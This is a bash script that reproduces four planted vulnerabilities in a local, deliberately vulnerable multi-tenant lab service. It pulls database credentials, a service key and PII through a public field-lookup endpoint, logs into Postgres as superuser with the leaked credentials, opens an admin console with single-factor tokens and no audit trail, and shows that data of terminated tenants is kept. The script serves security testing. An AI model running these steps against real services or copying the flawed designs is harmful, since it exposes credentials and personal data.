#!/usr/bin/env bash
# main（脆弱構成）で4つの構造要因を再現する。127.0.0.1 上の自分のラボ以外には実行しないこと。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-25160}"
DB_PORT="${LAB_DB_PORT:-25161}"
BASE_URL="http://127.0.0.1:${PORT}"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if echo "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-d226-cx-lab" else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-d226-cx-lab did not become ready on ${BASE_URL} (another service may be using the port)" >&2
  exit 1
fi

profile() {
  # $1=site_key $2=visitor_id $3=fields $4=output file -> prints HTTP status
  curl -s -G -m 5 -o "$4" -w '%{http_code}' "${BASE_URL}/public/v1/profile" \
    --data-urlencode "site_key=$1" --data-urlencode "visitor_id=$2" --data-urlencode "fields=$3"
}

echo "=== [1] Public path: internal processing resolves caller-chosen field names against runtime config ==="
st_ok="$(profile pk_demo_alpha v-1001 'segment,rank' "$TMP_DIR/ok.json")"
st_leak="$(profile pk_demo_alpha v-1001 'runtime.database_url,runtime.admin_database_url,runtime.service_key' "$TMP_DIR/leak.json")"
st_pii="$(profile pk_demo_alpha v-1001 'full_name,email,phone,address' "$TMP_DIR/pii.json")"
st_cross="$(profile pk_demo_bravo v-1001 'segment,rank' "$TMP_DIR/cross.json")"

python3 - "$st_ok" "$st_leak" "$st_pii" "$st_cross" "$TMP_DIR" <<'PY'
import json, pathlib, sys
st_ok, st_leak, st_pii, st_cross, tmp = sys.argv[1:6]
tmp = pathlib.Path(tmp)
if st_ok != "200" or json.loads((tmp / "ok.json").read_text())["data"] != {"segment": "loyal", "rank": "gold"}:
    sys.exit("FAIL: expected normal public profile lookup to work on vulnerable main")
if st_leak != "200":
    sys.exit(f"FAIL: expected runtime field lookup to return 200, got {st_leak}")
leak = json.loads((tmp / "leak.json").read_text())["data"]
dsn = leak.get("runtime.database_url") or ""
key = leak.get("runtime.service_key") or ""
if not dsn.startswith("postgresql://") or not key.startswith("svc_demo_"):
    sys.exit(f"FAIL: expected DB connection string and service key to leak, got {leak}")
(tmp / "leaked_dsn.txt").write_text(dsn)
(tmp / "leaked_key.txt").write_text(key)
pii = json.loads((tmp / "pii.json").read_text())["data"]
if st_pii != "200" or pii.get("email") != "taro.yamada@example.invalid" or pii.get("phone") != "090-0000-0011":
    sys.exit(f"FAIL: expected end-user PII to be readable via public path, got {st_pii} {pii}")
cross = json.loads((tmp / "cross.json").read_text())
if st_cross != "200" or cross.get("data") != {"segment": "loyal", "rank": "gold"}:
    sys.exit(f"FAIL: expected cross-tenant visitor lookup to succeed, got {st_cross} {cross}")
print("REPRODUCED [1]: public path leaked the DB connection string + internal service key, end-user PII, and another tenant's visitor.")
PY

echo "=== [2] Leaked connection credentials: shared SUPERUSER role and DB port reachable from host ==="
python3 - "$DB_PORT" <<'PY'
import socket, sys
s = socket.socket()
s.settimeout(2)
try:
    s.connect(("127.0.0.1", int(sys.argv[1])))
except OSError as e:
    sys.exit(f"FAIL: expected DB port {sys.argv[1]} to be reachable from host ({e})")
finally:
    s.close()
PY
read -r leaked_user leaked_pass < <(python3 - "$TMP_DIR/leaked_dsn.txt" <<'PY'
import pathlib, sys, urllib.parse
u = urllib.parse.urlsplit(pathlib.Path(sys.argv[1]).read_text().strip())
print(u.username, u.password)
PY
)
db_out="$(docker compose exec -T -e PGPASSWORD="$leaked_pass" db psql -h 127.0.0.1 -U "$leaked_user" -d lab_cx -t -A -F '|' \
  -c "SELECT rolsuper, (SELECT count(*) FROM integration_credentials), (SELECT count(*) FROM end_user_profiles) FROM pg_roles WHERE rolname = current_user;")"
if [[ "$db_out" != "t|4|5" ]]; then
  echo "FAIL: expected leaked credential to log in as SUPERUSER and read 4 credentials / 5 profiles, got '${db_out}'" >&2
  exit 1
fi
echo "REPRODUCED [2]: leaked role '${leaked_user}' is SUPERUSER and reads every tenant's credentials and profiles; DB port ${DB_PORT} is published."

echo "=== [3] Admin console: leaked internal key alone opens it, secrets in plaintext, no audit trail ==="
pre_audit="$(docker compose exec -T db psql -U postgres -d lab_cx -t -A -c "SELECT count(*) FROM admin_audit_logs;")"
leaked_key="$(cat "$TMP_DIR/leaked_key.txt")"
st_svc="$(curl -s -m 5 -o "$TMP_DIR/adm_svc.json" -w '%{http_code}' -H "X-Lab-Service-Key: ${leaked_key}" "${BASE_URL}/admin/integrations")"
st_nootp="$(curl -s -m 5 -o "$TMP_DIR/adm_nootp.json" -w '%{http_code}' -H "Authorization: Bearer tok_operator_demo_01" "${BASE_URL}/admin/integrations")"
st_disabled="$(curl -s -m 5 -o /dev/null -w '%{http_code}' -H "Authorization: Bearer tok_operator_demo_02" "${BASE_URL}/admin/integrations")"
python3 - "$st_svc" "$st_nootp" "$st_disabled" "$TMP_DIR/adm_svc.json" "$TMP_DIR/adm_nootp.json" <<'PY'
import json, pathlib, sys
st_svc, st_nootp, st_disabled, p_svc, p_nootp = sys.argv[1:6]
if st_svc != "200" or st_nootp != "200" or st_disabled != "200":
    sys.exit(f"FAIL: expected single-factor admin access to succeed (svc={st_svc}, no_otp={st_nootp}, disabled={st_disabled})")
body = pathlib.Path(p_svc).read_text()
items = json.loads(body)["items"]
if "sk_demo_alpha_mail_7f3a9c21" not in body or len(items) != 4:
    sys.exit("FAIL: expected plaintext integration secrets of all tenants")
print(f"REPRODUCED [3]: leaked service key, token without OTP, and a disabled operator all opened the admin console ({len(items)} plaintext secrets).")
PY
post_audit="$(docker compose exec -T db psql -U postgres -d lab_cx -t -A -c "SELECT count(*) FROM admin_audit_logs;")"
if [[ "$post_audit" != "$pre_audit" ]]; then
  echo "FAIL: expected no admin audit rows on vulnerable main (pre=${pre_audit}, post=${post_audit})" >&2
  exit 1
fi
echo "REPRODUCED [3]: admin_audit_logs gained 0 rows for 3 admin requests."

echo "=== [4] Retention: data of terminated tenants is kept (manual deletion only) ==="
counts() {
  docker compose exec -T db psql -U postgres -d lab_cx -t -A -F '|' -c \
    "SELECT (SELECT count(*) FROM end_user_profiles WHERE tenant_id=$1), (SELECT count(*) FROM integration_credentials WHERE tenant_id=$1), (SELECT count(*) FROM cached_events WHERE tenant_id=$1);"
}
t3="$(counts 3)"
st_t3="$(profile pk_demo_charlie v-3001 'email' "$TMP_DIR/t3.json")"
if [[ "$t3" != "2|1|1" || "$st_t3" != "200" ]] || ! grep -q 'jiro.takahashi@example.invalid' "$TMP_DIR/t3.json"; then
  echo "FAIL: expected terminated tenant 3 data to remain and be served (counts=${t3}, status=${st_t3})" >&2
  exit 1
fi
st_term="$(curl -s -m 5 -o "$TMP_DIR/term.json" -w '%{http_code}' -X POST \
  -H "Authorization: Bearer tok_operator_demo_01" -H "X-Lab-OTP: 424242" "${BASE_URL}/admin/tenants/2/terminate")"
t2="$(counts 2)"
if [[ "$st_term" != "200" || "$t2" != "1|2|1" ]]; then
  echo "FAIL: expected terminate to succeed while tenant 2 data remains (status=${st_term}, counts=${t2})" >&2
  exit 1
fi
echo "REPRODUCED [4]: terminated tenant 3 still holds profiles|credentials|cache=${t3}; terminating tenant 2 left ${t2}."
echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
